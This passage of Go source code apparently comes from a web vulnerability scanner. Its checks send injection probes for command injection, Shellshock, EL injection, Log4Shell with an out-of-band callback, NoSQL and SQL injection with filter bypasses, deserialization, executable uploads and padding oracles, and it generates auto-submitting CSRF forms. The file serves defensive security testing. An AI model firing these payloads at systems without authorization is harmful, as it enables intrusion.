					Severity:    SeverityCritical,
					URL:         target,
					Payload:     header + ": " + payload,
					Evidence:    fmt.Sprintf("Confirmed: sleep 5 = %v, sleep 10 = %v", elapsed.Round(time.Millisecond), elapsed2.Round(time.Millisecond)),
					Description: "Shellshock (CVE-2014-6271): Bash function injection via HTTP headers allows remote code execution",
				}}
			}
		}
	}
	return nil
}

func (s *Scanner) checkELInjection(target string, client *http.Client) []Finding {
	baseStart := time.Now()
	doGet(client, target)
	baseline := time.Since(baseStart)

	payloads := []string{
		"${T(java.lang.Thread).sleep(5000)}",
		"#{T(java.lang.Thread).sleep(5000)}",
	}
	params := paramsOr(target, "q", "search", "input")

	for _, param := range params {
		for _, payload := range payloads {
			testURL := injectParam(target, param, payload)
			start := time.Now()
			_, _, err := doGet(client, testURL)
			elapsed := time.Since(start)
			if err != nil {
				continue
			}
			if elapsed > 4500*time.Millisecond && elapsed > baseline+3*time.Second {
				confirmPayload := strings.Replace(payload, "5000", "10000", 1)
				confirmURL := injectParam(target, param, confirmPayload)
				start2 := time.Now()
				_, _, err2 := doGet(client, confirmURL)
				elapsed2 := time.Since(start2)
				if err2 == nil && elapsed2 > 9*time.Second {
					return []Finding{{
						CheckName:   "el-injection",
						Severity:    SeverityCritical,
						URL:         testURL,
						Parameter:   param,
						Payload:     payload,
						Evidence:    fmt.Sprintf("Confirmed: sleep 5s = %v, sleep 10s = %v", elapsed.Round(time.Millisecond), elapsed2.Round(time.Millisecond)),
						Description: "Expression Language injection: Java EL expression evaluated causing time delay, enables remote code execution",
					}}
				}
			}
		}
	}
	return nil
}

func (s *Scanner) checkPerlOpen(target string, client *http.Client) []Finding {
	payload := "|sleep 5"
	params := paramsOr(target, "file", "path")

	baseStart := time.Now()
	doGet(client, target)
	baseline := time.Since(baseStart)

	for _, param := range params {
		testURL := injectParam(target, param, payload)
		start := time.Now()
		_, _, err := doGet(client, testURL)
		elapsed := time.Since(start)
		if err == nil && elapsed > 4500*time.Millisecond && elapsed > baseline+3*time.Second {
			confirmURL := injectParam(target, param, "|sleep 10")
			start2 := time.Now()
			_, _, err2 := doGet(client, confirmURL)
			elapsed2 := time.Since(start2)
			if err2 == nil && elapsed2 > 9*time.Second {
				return []Finding{{
					CheckName:   "perl-open",
					Severity:    SeverityCritical,
					URL:         testURL,
					Parameter:   param,
					Payload:     payload,
					Evidence:    fmt.Sprintf("Confirmed: sleep 5 = %v, sleep 10 = %v", elapsed.Round(time.Millisecond), elapsed2.Round(time.Millisecond)),
					Description: "Perl open() injection: pipe character triggers command execution via Perl's open function",
				}}
			}
		}
		postBody := injectBodyParam(nil, param, payload)
		start = time.Now()
		_, _, err = doPost(client, target, "application/x-www-form-urlencoded", postBody)
		elapsed = time.Since(start)
		if err == nil && elapsed > 4500*time.Millisecond && elapsed > baseline+3*time.Second {
			return []Finding{{
				CheckName:   "perl-open",
				Severity:    SeverityCritical,
				URL:         target,
				Parameter:   param + " (POST body)",
				Payload:     payload,
				Evidence:    fmt.Sprintf("Response delayed by %v", elapsed.Round(time.Millisecond)),
				Description: "Perl open() injection via POST: pipe character triggers command execution",
			}}
		}
	}
	return nil
}

func (s *Scanner) checkRubyOpen(target string, client *http.Client) []Finding {
	payload := "| sleep 5"
	params := paramsOr(target, "file", "path")

	baseStart := time.Now()
	doGet(client, target)
	baseline := time.Since(baseStart)

	for _, param := range params {
		testURL := injectParam(target, param, payload)
		start := time.Now()
		_, _, err := doGet(client, testURL)
		elapsed := time.Since(start)
		if err == nil && elapsed > 4500*time.Millisecond && elapsed > baseline+3*time.Second {
			confirmURL := injectParam(target, param, "| sleep 10")
			start2 := time.Now()
			_, _, err2 := doGet(client, confirmURL)
			elapsed2 := time.Since(start2)
			if err2 == nil && elapsed2 > 9*time.Second {
				return []Finding{{
					CheckName:   "ruby-open",
					Severity:    SeverityCritical,
					URL:         testURL,
					Parameter:   param,
					Payload:     payload,
					Evidence:    fmt.Sprintf("Confirmed: sleep 5 = %v, sleep 10 = %v", elapsed.Round(time.Millisecond), elapsed2.Round(time.Millisecond)),
					Description: "Ruby open() injection: pipe with space triggers command execution via Ruby's Kernel#open",
				}}
			}
		}
	}
	return nil
}

// --- Additional Vulnerability Checks ---

func (s *Scanner) checkESIInjection(target string, client *http.Client) []Finding {
	// An edge server that processes ESI removes the comment tag, joining the
	// two markers; an application that only echoes input keeps the tag.
	payload := `pry<esi:comment text="x"/>esi`
	const processed = "pryesi"
	baseline, _, _ := doGet(client, target)
	if strings.Contains(baseline, processed) {
		return nil
	}
	params := paramsOr(target, "q", "search", "input", "content")
	for _, param := range params {
		testURL := injectParam(target, param, payload)
		body, resp, err := doGet(client, testURL)
		if err != nil {
			continue
		}
		if strings.Contains(body, processed) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "esi-injection",
				Severity:    SeverityHigh,
				URL:         testURL,
				Parameter:   param,
				Payload:     payload,
				Evidence:    "ESI comment tag was removed from the reflected value",
				Description: "Edge Side Include injection: ESI tags processed by edge server enabling SSRF and XSS",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkNoSQLi(target string, client *http.Client) []Finding {
	// Each payload has a control that looks the same but is not an operator.
	// Only a difference between the two is evidence; an application that just
	// echoes or rejects both answers them alike.
	type nosqlPayload struct {
		value   string
		control string
		desc    string
	}
	payloads := []nosqlPayload{
		{`{"$gt":""}`, `{"xgt":""}`, "MongoDB $gt operator"},
		{`[$ne]=1`, `[xne]=1`, "MongoDB $ne array injection"},
		{`|| '1'=='1`, `|| '1'=='2`, "JavaScript expression injection"},
	}
	params := paramsOr(target, "id", "username", "q", "search")

	for _, param := range params {
		for _, p := range payloads {
			testURL := injectParam(target, param, p.value)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}
			controlBody, _, err := doGet(client, injectParam(target, param, p.control))
			if err != nil {
				continue
			}
			lower, controlLower := strings.ToLower(body), strings.ToLower(controlBody)
			mongoError := (strings.Contains(lower, "mongo") || strings.Contains(lower, "bson")) &&
				!strings.Contains(controlLower, "mongo") && !strings.Contains(controlLower, "bson")
			diff := len(body) - len(controlBody)
			if mongoError || diff > 100 || diff < -100 {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "nosql-injection",
					Severity:    SeverityHigh,
					URL:         testURL,
					Parameter:   param,
					Payload:     p.value,
					Evidence:    fmt.Sprintf("Response differs: %s (%d bytes vs %d for the control %s)", p.desc, len(body), len(controlBody), p.control),
					Description: "NoSQL injection: application query manipulated via NoSQL operator injection",
				})}
			}
		}
	}
	return nil
}

// log4jIndicator reports a Log4j error marker in body that is neither the
// echoed payload nor already present on the unmodified page.
func log4jIndicator(body, baseline, payload string) bool {
	lower := strings.ToLower(strings.ReplaceAll(body, payload, ""))
	base := strings.ToLower(baseline)
	for _, ind := range []string{"jndi", "log4j", "classnotfound", "javax.naming"} {
		if strings.Contains(lower, ind) && !strings.Contains(base, ind) {
			return true
		}
	}
	return false
}

func (s *Scanner) checkLog4Shell(target string, client *http.Client) []Finding {
	var oobDomain string
	hasOOB := s.OOBClient != nil && s.OOBClient.Registered()
	if hasOOB {
		oobDomain = s.OOBClient.GeneratePayload("dns")
	}

	jndiPayload := "${jndi:ldap://127.0.0.1/test}"
	if hasOOB && oobDomain != "" {
		jndiPayload = fmt.Sprintf("${jndi:ldap://%s/test}", oobDomain)
	}

	baseline, _, _ := doGet(client, target)
	headerNames := []string{"User-Agent", "X-Forwarded-For", "Referer", "X-Api-Version"}
	for _, header := range headerNames {
		req, err := http.NewRequest("GET", target, nil)
		if err != nil {
			continue
		}
		req.Header.Set(header, jndiPayload)
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		body := string(bodyBytes)
		if log4jIndicator(body, baseline, jndiPayload) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "log4shell",
				Severity:    SeverityCritical,
				URL:         target,
				Payload:     header + ": " + jndiPayload,
				Evidence:    "Log4j/JNDI related string in response",
				Description: "Log4Shell (CVE-2021-44228): JNDI lookup injection via Log4j enables remote code execution",
			})}
		}
	}

	params := paramsOr(target, "q", "search", "username")
	for _, param := range params {
		testURL := injectParam(target, param, jndiPayload)
		body, resp, err := doGet(client, testURL)
		if err != nil {
			continue
		}
		if log4jIndicator(body, baseline, jndiPayload) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "log4shell",
				Severity:    SeverityCritical,
				URL:         testURL,
				Parameter:   param,
				Payload:     jndiPayload,
				Evidence:    "Log4j/JNDI related string in response",
				Description: "Log4Shell (CVE-2021-44228): JNDI lookup injection via query parameter enables remote code execution",
			})}
		}
	}

	postBody := injectBodyParam(nil, "username", jndiPayload)
	body, resp, err := doPost(client, target, "application/x-www-form-urlencoded", postBody)
	if err == nil {
		if log4jIndicator(body, baseline, jndiPayload) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "log4shell",
				Severity:    SeverityCritical,
				URL:         target,
				Parameter:   "username (POST body)",
				Payload:     jndiPayload,
				Evidence:    "Log4j/JNDI related string in response",
				Description: "Log4Shell (CVE-2021-44228): JNDI lookup injection via POST body enables remote code execution",
			})}
		}
	}

	// Register OOB expectation for the already-injected domain (two-phase collection).
	if hasOOB && oobDomain != "" && s.oobRegistry != nil {
		token := extractOOBToken(oobDomain)
		if token != "" {
			s.oobRegistry.Register(token, Finding{
				CheckName:   "log4shell",
				Severity:    SeverityCritical,
				URL:         target,
				Payload:     jndiPayload,
				Description: "Log4Shell (CVE-2021-44228) confirmed via OOB: JNDI lookup triggered DNS callback",
			})
		}
	}
	return nil
}

func (s *Scanner) checkDeserialization(target string, client *http.Client) []Finding {
	type deserPayload struct {
		body        string
		contentType string
		indicators  []string
		desc        string
	}
	payloads := []deserPayload{
		{
			body:        "\xac\xed\x00\x05sr\x00\x04Test",
			contentType: "application/octet-stream",
			indicators:  []string{"ClassNotFoundException", "InvalidClassException", "java.io.", "ObjectInputStream"},
			desc:        "Java deserialization magic bytes",
		},
		{
			body:        `O:4:"Test":0:{}`,
			contentType: "application/x-www-form-urlencoded",
			indicators:  []string{"unserialize()", "__wakeup", "allowed classes", "unserialize"},
			desc:        "PHP object deserialization",
		},
	}

	for _, p := range payloads {
		body, resp, err := doPost(client, target, p.contentType, p.body)
		if err != nil {
			continue
		}
		lower := strings.ToLower(body)
		for _, ind := range p.indicators {
			if strings.Contains(lower, strings.ToLower(ind)) {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "deserialization",
					Severity:    SeverityCritical,
					URL:         target,
					Payload:     p.desc,
					Evidence:    "Deserialization indicator: " + ind,
					Description: "Insecure deserialization: application processes serialized objects enabling potential remote code execution",
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkFileUpload(target string, client *http.Client) []Finding {
	marker := "pry-upload-test-7f3a"
	extensions := []string{".php", ".jsp", ".aspx"}

	for _, ext := range extensions {
		var buf bytes.Buffer
		writer := multipart.NewWriter(&buf)
		part, err := writer.CreateFormFile("file", "test"+ext)
		if err != nil {
			continue
		}
		part.Write([]byte("<?pry " + marker + " ?>"))
		writer.Close()

		req, err := http.NewRequest("POST", target, &buf)
		if err != nil {
			continue
		}
		req.Header.Set("Content-Type", writer.FormDataContentType())
		resp, err := client.Do(req)
		if err != nil {
			continue
		}
		bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
		resp.Body.Close()
		body := string(bodyBytes)

		if strings.Contains(body, marker) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "file-upload",
				Severity:    SeverityHigh,
				URL:         target,
				Payload:     "test" + ext,
				Evidence:    "Upload marker reflected in response",
				Description: "Dangerous file upload: server accepts executable file extensions without validation",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkStoredXSSProbe(target string, client *http.Client) []Finding {
	canary := fmt.Sprintf("<pry-xss-%d>", time.Now().UnixNano()%100000)
	params := paramsOr(target, "name", "comment", "title", "message", "body", "content", "description", "feedback")

	for _, param := range params {
		postBody := injectBodyParam(nil, param, canary)
		doPost(client, target, "application/x-www-form-urlencoded", postBody)
	}

	body, resp, err := doGet(client, target)
	if err != nil {
		return nil
	}
	if strings.Contains(body, canary) {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "stored-xss-probe",
			Severity:    SeverityHigh,
			URL:         target,
			Payload:     canary,
			Evidence:    "Canary tag found unencoded in subsequent GET response",
			Description: "Stored XSS indicator: injected HTML tag persisted and reflected without encoding",
		})}
	}
	return nil
}

func (s *Scanner) checkSuspectTransform(target string, client *http.Client) []Finding {
	type transformProbe struct {
		input    string
		expected string
		desc     string
	}
	probes := []transformProbe{
		{"7*7", "49", "arithmetic evaluation"},
		{"{{7*7}}", "49", "template expression evaluation"},
		{`\u0041`, "A", "unicode escape processing"},
		{"zx%23%3Cq%3Ezy", "zx#<q>zy", "URL decode and reflect"},
	}
	params := paramsOr(target, "q", "search", "input", "name")

	for _, param := range params {
		for _, probe := range probes {
			testURL := injectParam(target, param, probe.input)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}
			if strings.Contains(body, probe.expected) && !strings.Contains(body, probe.input) {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "suspect-transform",
					Severity:    SeverityMedium,
					URL:         testURL,
					Parameter:   param,
					Payload:     probe.input,
					Evidence:    fmt.Sprintf("Input %q transformed to %q: %s", probe.input, probe.expected, probe.desc),
					Description: "Suspect input transformation detected: server evaluates or transforms input suggesting code execution or template injection",
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkIISTilde(target string, client *http.Client) []Finding {
	_, baseResp, err := doGet(client, targetBase(target)+"/pry-nonexistent-baseline-404")
	if err != nil {
		return nil
	}
	baseStatus := baseResp.StatusCode

	tildePatterns := []string{"/~1", "/a~1", "/a~1.aspx", "/*~1*/.aspx"}
	for _, pattern := range tildePatterns {
		_, resp, err := doGet(client, targetBase(target)+pattern)
		if err != nil {
			continue
		}
		if resp.StatusCode != baseStatus && resp.StatusCode != http.StatusBadRequest {
			return []Finding{withRaw(resp, "", Finding{
				CheckName:   "iis-tilde",
				Severity:    SeverityMedium,
				URL:         targetBase(target) + pattern,
				Payload:     pattern,
				Evidence:    fmt.Sprintf("Tilde pattern returned status %d (baseline=%d)", resp.StatusCode, baseStatus),
				Description: "IIS short name enumeration: server responds differently to tilde (~) patterns, indicating Windows 8.3 short filename disclosure",
			})}
		}
	}
	return nil
}

// similarLength reports whether two body lengths are within 10% of each other.
func similarLength(a, b int) bool {
	d := a - b
	if d < 0 {
		d = -d
	}
	max := a
	if b > max {
		max = b
	}
	return d <= max/10
}

func (s *Scanner) checkBackslashPowered(target string, client *http.Client) []Finding {
	baseBody, baseResp, err := doGet(client, targetBase(target)+"/")
	if err != nil {
		return nil
	}
	baseStatus := baseResp.StatusCode
	baseLen := len(baseBody)
	notFoundBody, notFoundResp, _ := doGet(client, targetBase(target)+"/pry-nonexistent-baseline-404")

	type bsProbe struct {
		path string
		desc string
	}
	probes := []bsProbe{
		{"/%5c", "encoded backslash"},
		{"/%5c..%5c", "encoded backslash traversal"},
		{"/.%5c", "dot backslash"},
		{"/..%5c..%5c", "double backslash traversal"},
	}

	for _, probe := range probes {
		body, resp, err := doGet(client, targetBase(target)+probe.path)
		if err != nil {
			continue
		}
		lenDiff := len(body) - baseLen
		if lenDiff < 0 {
			lenDiff = -lenDiff
		}
		// An error page (404, 400, ...) for an odd path is the normal answer.
		// So is a catch-all page that also serves any made-up path.
		if resp.StatusCode >= 400 {
			continue
		}
		if notFoundResp != nil && resp.StatusCode == notFoundResp.StatusCode && similarLength(len(body), len(notFoundBody)) {
			continue
		}
		if resp.StatusCode != baseStatus || (baseLen > 0 && lenDiff > baseLen/2 && len(body) > 50) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "backslash-powered",
				Severity:    SeverityMedium,
				URL:         targetBase(target) + probe.path,
				Payload:     probe.path,
				Evidence:    fmt.Sprintf("Path normalization via %s: status=%d (baseline=%d), len=%d (baseline=%d)", probe.desc, resp.StatusCode, baseStatus, len(body), baseLen),
				Description: "Backslash-powered path normalization: server processes backslash differently, indicating potential path traversal or access control bypass",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkWebCacheDeception(target string, client *http.Client) []Finding {
	baseBody, _, err := doGet(client, target)
	if err != nil || len(baseBody) < 100 {
		return nil
	}

	extensions := []string{".css", ".js", ".png", ".jpg", ".gif", ".ico"}
	for _, ext := range extensions {
		testURL := targetBase(target) + "/nonexistent" + ext
		body, resp, err := doGet(client, testURL)
		if err != nil {
			continue
		}

		cacheControl := resp.Header.Get("Cache-Control")
		xCache := resp.Header.Get("X-Cache")
		hasCaching := strings.Contains(cacheControl, "public") ||
			strings.Contains(cacheControl, "max-age") ||
			strings.Contains(strings.ToLower(xCache), "hit") ||
			resp.Header.Get("Age") != ""

		if hasCaching && len(body) > 100 && len(body) >= len(baseBody)/2 {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "web-cache-deception",
				Severity:    SeverityHigh,
				URL:         testURL,
				Payload:     ext,
				Evidence:    fmt.Sprintf("Cacheable response (Cache-Control: %s) with %d bytes for fake static path", cacheControl, len(body)),
				Description: "Web cache deception: appending static file extensions returns authenticated content with caching headers, allowing attackers to steal cached sensitive data",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkPHPObjectInjection(target string, client *http.Client) []Finding {
	phpPayloads := []string{
		`O:8:"stdClass":0:{}`,
		`a:1:{i:0;O:8:"stdClass":0:{}}`,
		`O:3:"Foo":1:{s:3:"bar";s:4:"test";}`,
	}
	phpErrors := []string{
		"unserialize()",
		"__wakeup",
		"__destruct",
		"allowed_classes",
		"is not a valid serialized",
	}

	params := paramsOr(target, "data", "obj", "input", "payload", "token", "session")
	for _, param := range params {
		for _, payload := range phpPayloads {
			testURL := injectParam(target, param, payload)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}
			lower := strings.ToLower(body)
			for _, indicator := range phpErrors {
				if strings.Contains(lower, strings.ToLower(indicator)) {
					return []Finding{withRaw(resp, body, Finding{
						CheckName:   "php-object-injection",
						Severity:    SeverityCritical,
						URL:         testURL,
						Parameter:   param,
						Payload:     payload,
						Evidence:    truncate(body, 200),
						Description: "PHP object injection: server processes serialized PHP objects, potentially leading to remote code execution via magic methods",
					})}
				}
			}
		}
	}

	postParams := params
	if len(postParams) > 3 {
		postParams = postParams[:3]
	}
	for _, param := range postParams {
		postBody := injectBodyParam(nil, param, phpPayloads[0])
		body, resp, err := doPost(client, target, "application/x-www-form-urlencoded", postBody)
		if err != nil {
			continue
		}
		lower := strings.ToLower(body)
		for _, indicator := range phpErrors {
			if strings.Contains(lower, strings.ToLower(indicator)) {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "php-object-injection",
					Severity:    SeverityCritical,
					URL:         target,
					Parameter:   param + " (POST body)",
					Payload:     phpPayloads[0],
					Evidence:    truncate(body, 200),
					Description: "PHP object injection: server processes serialized PHP objects in POST body, potentially leading to remote code execution",
				})}
			}
		}
	}

	return nil
}

func (s *Scanner) checkClientPathTraversal(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil {
		return nil
	}

	type cptPattern struct {
		source string
		sink   string
		desc   string
	}
	patterns := []cptPattern{
		{"location.hash", "innerHTML", "location.hash used with innerHTML"},
		{"location.hash", "document.write", "location.hash used with document.write"},
		{"location.pathname", "innerHTML", "location.pathname used with innerHTML"},
		{"location.pathname", "document.write", "location.pathname used with document.write"},
		{"location.search", "innerHTML", "location.search used with innerHTML"},
		{"location.href", "innerHTML", "location.href used with innerHTML"},
		{"window.name", "innerHTML", "window.name used with innerHTML"},
		{"document.referrer", "innerHTML", "document.referrer used with innerHTML"},
	}

	for _, p := range patterns {
		if strings.Contains(body, p.source) && strings.Contains(body, p.sink) {
			return []Finding{withRaw(resp, body, Finding{
				CheckName:   "client-path-traversal",
				Severity:    SeverityMedium,
				URL:         target,
				Evidence:    fmt.Sprintf("Source %q and sink %q both present: %s", p.source, p.sink, p.desc),
				Description: "Client-side path traversal: JavaScript uses URL path components in DOM manipulation, enabling client-side attacks via crafted URLs",
			})}
		}
	}
	return nil
}

func (s *Scanner) checkHTTPoxy(target string, client *http.Client) []Finding {
	proxyHost := "pry-httpoxy-test.invalid"
	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Header.Set("Proxy", "http://"+proxyHost)

	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	bodyBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	body := string(bodyBytes)

	if strings.Contains(body, proxyHost) {
		return []Finding{withRaw(resp, body, Finding{
			CheckName:   "httpoxy",
			Severity:    SeverityHigh,
			URL:         target,
			Payload:     "Proxy: http://" + proxyHost,
			Evidence:    truncate(body, 200),
			Description: "HTTPoxy vulnerability: application reflects or uses the Proxy header value, allowing attackers to intercept outgoing HTTP requests",
		})}
	}
	return nil
}

func (s *Scanner) checkSRICheck(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil {
		return nil
	}
	lower := strings.ToLower(body)

	externalIndicators := []string{
		"src=\"http", "src='http", "href=\"http", "href='http",
		"src=\"//", "href=\"//",
	}
	hasExternal := false
	for _, ind := range externalIndicators {
		if strings.Contains(lower, ind) {
			hasExternal = true
			break
		}
	}
	if !hasExternal {
		return nil
	}

	if strings.Contains(lower, "integrity=") {
		return nil
	}

	return []Finding{withRaw(resp, body, Finding{
		CheckName:   "sri-check",
		Severity:    SeverityInfo,
		URL:         target,
		Evidence:    "External resources loaded without integrity attributes",
		Description: "Missing Subresource Integrity: external scripts or stylesheets loaded without integrity attribute, risking supply-chain attacks if CDN is compromised",
	})}
}

func (s *Scanner) checkDNSRebinding(target string, client *http.Client) []Finding {
	baseBody, _, err := doGet(client, target)
	if err != nil || len(baseBody) < 50 {
		return nil
	}

	req, err := http.NewRequest("GET", target, nil)
	if err != nil {
		return nil
	}
	req.Host = "evil.pry-rebind-test.com"

	resp, err := client.Do(req)
	if err != nil {
		return nil
	}
	defer resp.Body.Close()
	altBytes, _ := io.ReadAll(io.LimitReader(resp.Body, 1<<20))
	altBody := string(altBytes)

	if resp.StatusCode == 200 && altBody == baseBody {
		return []Finding{withRaw(resp, altBody, Finding{
			CheckName:   "dns-rebinding",
			Severity:    SeverityMedium,
			URL:         target,
			Payload:     "Host: evil.pry-rebind-test.com",
			Evidence:    "Server returned identical content with altered Host header",
			Description: "DNS rebinding susceptibility: server does not validate Host header, allowing DNS rebinding attacks to bypass same-origin policy",
		})}
	}
	return nil
}

func (s *Scanner) checkHTML5Audit(target string, client *http.Client) []Finding {
	body, resp, err := doGet(client, target)
	if err != nil {
		return nil
	}

	type h5Pattern struct {
		pattern string
		desc    string
	}
	dangerousPatterns := []h5Pattern{
		{"postMessage(", "postMessage without origin check"},
		{"addEventListener('message'", "message event listener"},
		{"addEventListener(\"message\"", "message event listener"},
		{"localStorage.setItem", "localStorage usage for data storage"},
		{"sessionStorage.setItem", "sessionStorage usage for data storage"},
		{"eval(", "eval() usage"},
		{"document.write(", "document.write() usage"},
		{"new Function(", "Function constructor (eval equivalent)"},
	}

	var findings []Finding
	for _, p := range dangerousPatterns {
		if !strings.Contains(body, p.pattern) {
			continue
		}
		if p.pattern == "postMessage(" {
			if strings.Contains(body, "event.origin") || strings.Contains(body, "e.origin") {
				continue
			}
		}
		findings = append(findings, withRaw(resp, body, Finding{
			CheckName:   "html5-audit",
			Severity:    SeverityInfo,
			URL:         target,
			Evidence:    fmt.Sprintf("Dangerous HTML5 pattern: %s", p.desc),
			Description: "HTML5 security audit: potentially dangerous HTML5 API usage detected that may lead to XSS or data exposure",
		}))
	}
	return findings
}

func (s *Scanner) checkSQLiTamper(target string, client *http.Client) []Finding {
	type tamperPayload struct {
		value string
		desc  string
	}
	payloads := []tamperPayload{
		{"1%252527", "double URL encoded quote"},
		{"1'/**/OR/**/1=1--", "comment-based whitespace bypass"},
		{"1' /*!OR*/ 1=1--", "MySQL version comment bypass"},
		{"1'+UnIoN+SeLeCt+NuLl--", "mixed case UNION SELECT"},
	}
	sqlErrors := []string{
		"you have an error in your sql syntax",
		"unclosed quotation mark",
		"syntax error",
		"unexpected end of sql",
		"sql command not properly ended",
		"pg_query",
		"sqlstate",
		"ora-",
		"microsoft ole db",
		"odbc sql server driver",
	}

	params := paramsOr(target, "id", "q", "search", "username")
	for _, param := range params {
		for _, payload := range payloads {
			testURL := injectParam(target, param, payload.value)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}
			lower := strings.ToLower(body)
			for _, sqlErr := range sqlErrors {
				if strings.Contains(lower, sqlErr) {
					return []Finding{withRaw(resp, body, Finding{
						CheckName:   "sqli-tamper",
						Severity:    SeverityHigh,
						URL:         testURL,
						Parameter:   param,
						Payload:     payload.value,
						Evidence:    truncate(body, 200),
						Description: fmt.Sprintf("SQL injection with WAF bypass (%s): tampered payload triggered SQL error", payload.desc),
					})}
				}
			}
		}
	}
	return nil
}

func (s *Scanner) checkTypeConfusion(target string, client *http.Client) []Finding {
	params := paramsOr(target, "id", "admin", "role", "active", "verified")

	for _, param := range params {
		baseURL := injectParam(target, param, "1")
		baseBody, baseResp, err := doGet(client, baseURL)
		if err != nil {
			continue
		}

		type tcProbe struct {
			value string
			desc  string
		}
		typeProbes := []tcProbe{
			{"true", "boolean true"},
			{"0", "zero string"},
			{"[]", "empty array"},
			{"null", "null string"},
			{"{}", "empty object"},
			{"0e1", "scientific notation zero"},
		}

		for _, probe := range typeProbes {
			testURL := injectParam(target, param, probe.value)
			body, resp, err := doGet(client, testURL)
			if err != nil {
				continue
			}

			if resp.StatusCode != baseResp.StatusCode && resp.StatusCode == 200 && baseResp.StatusCode != 200 {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "type-confusion",
					Severity:    SeverityMedium,
					URL:         testURL,
					Parameter:   param,
					Payload:     probe.value,
					Evidence:    fmt.Sprintf("Type-confused value %q changed status: %d->%d", probe.value, baseResp.StatusCode, resp.StatusCode),
					Description: fmt.Sprintf("Type confusion: parameter accepts %s causing different behavior, indicating weak type checking", probe.desc),
				})}
			}

			if len(body) > len(baseBody)*2 && len(body) > 100 {
				return []Finding{withRaw(resp, body, Finding{
					CheckName:   "type-confusion",
					Severity:    SeverityMedium,
					URL:         testURL,
					Parameter:   param,
					Payload:     probe.value,
					Evidence:    fmt.Sprintf("Type-confused value %q returned %d bytes vs baseline %d bytes", probe.value, len(body), len(baseBody)),
					Description: fmt.Sprintf("Type confusion: parameter accepts %s returning different content, suggesting type coercion bypass", probe.desc),
				})}
			}
		}
	}
	return nil
}

func (s *Scanner) checkPaddingOracle(target string, client *http.Client) []Finding {
	_, baseResp, err := doGet(client, target)
	if err != nil {
		return nil
	}

	for _, cookie := range baseResp.Cookies() {
		decoded, decErr := base64.StdEncoding.DecodeString(cookie.Value)
		if decErr != nil || len(decoded) < 16 {
			decoded, decErr = base64.URLEncoding.DecodeString(cookie.Value)
			if decErr != nil || len(decoded) < 16 {
				continue
			}
		}

		modified := make([]byte, len(decoded))
		copy(modified, decoded)

		var responses []int
		for i := 0; i < 3; i++ {
			modified[len(modified)-1] = byte(i)
			tampered := base64.StdEncoding.EncodeToString(modified)

			req, reqErr := http.NewRequest("GET", target, nil)
			if reqErr != nil {
				continue
			}
			req.AddCookie(&http.Cookie{Name: cookie.Name, Value: tampered})
			resp, doErr := client.Do(req)
			if doErr != nil {
				continue
			}
			resp.Body.Close()
			responses = append(responses, resp.StatusCode)
		}

		if len(responses) >= 3 && (responses[0] != responses[1] || responses[1] != responses[2]) {
			return []Finding{{
				CheckName:   "padding-oracle",
				Severity:    SeverityHigh,
				URL:         target,
				Parameter:   cookie.Name + " (cookie)",
				Payload:     "Modified last byte of encrypted cookie",
				Evidence:    fmt.Sprintf("Different responses for padding variations: status codes %v", responses),
				Description: "Padding oracle detected: server responds differently to modified encrypted values, enabling decryption of sensitive data without the key",
			}}
		}
	}
	return nil
}

// GroupFindings groups findings by CheckName.
func GroupFindings(findings []Finding) map[string][]Finding {
	groups := make(map[string][]Finding)
	for _, f := range findings {
		groups[f.CheckName] = append(groups[f.CheckName], f)
	}
	return groups
}

// DeduplicateFindings removes duplicate findings (same CheckName + URL + Parameter).
func DeduplicateFindings(findings []Finding) []Finding {
	seen := make(map[string]bool)
	var deduped []Finding
	for _, f := range findings {
		key := f.CheckName + "|" + f.URL + "|" + f.Parameter
		if seen[key] {
			continue
		}
		seen[key] = true
		deduped = append(deduped, f)
	}
	return deduped
}

// GenerateCSRFPoC generates an HTML proof-of-concept form for a CSRF vulnerability.
func GenerateCSRFPoC(targetURL, method string, params map[string]string) string {
	var fields strings.Builder
	for name, value := range params {
		fields.WriteString(fmt.Sprintf("  <input type=\"hidden\" name=\"%s\" value=\"%s\" />\n",
			strings.ReplaceAll(name, `"`, "&quot;"),
			strings.ReplaceAll(value, `"`, "&quot;")))
	}
	if method == "" {
		method = "POST"
	}
	return fmt.Sprintf(`<html>
<body>
<h1>CSRF Proof of Concept</h1>
<form action="%s" method="%s">
%s  <input type="submit" value="Submit" />
</form>
<script>document.forms[0].submit();</script>
</body>
</html>`,
		strings.ReplaceAll(targetURL, `"`, "&quot;"),
		strings.ReplaceAll(method, `"`, "&quot;"),
		fields.String())
}
